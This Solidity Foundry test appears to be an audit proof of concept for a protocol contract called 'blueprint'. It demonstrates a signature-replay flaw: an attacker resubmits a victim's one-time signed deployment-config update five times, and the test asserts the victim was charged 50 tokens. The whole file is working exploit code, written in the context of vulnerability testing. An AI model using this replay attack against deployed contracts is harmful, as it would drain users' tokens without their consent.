// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_420_L10_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    bytes32 internal pid;
    bytes32 internal requestID;
    bytes internal sig;
    string internal url;
    string internal config;

    function _setup() private {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        attacker = address(0xBAD);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        pid = keccak256("replay-project");
        url = "app.crestal.network";

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(pid, "proposal", address(0), url, address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        config = "config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);

        // Victim legitimately executes the signed update once.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config, sig);
        }
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 50e18, "victim was not charged repeatedly via signature replay");
    }
}
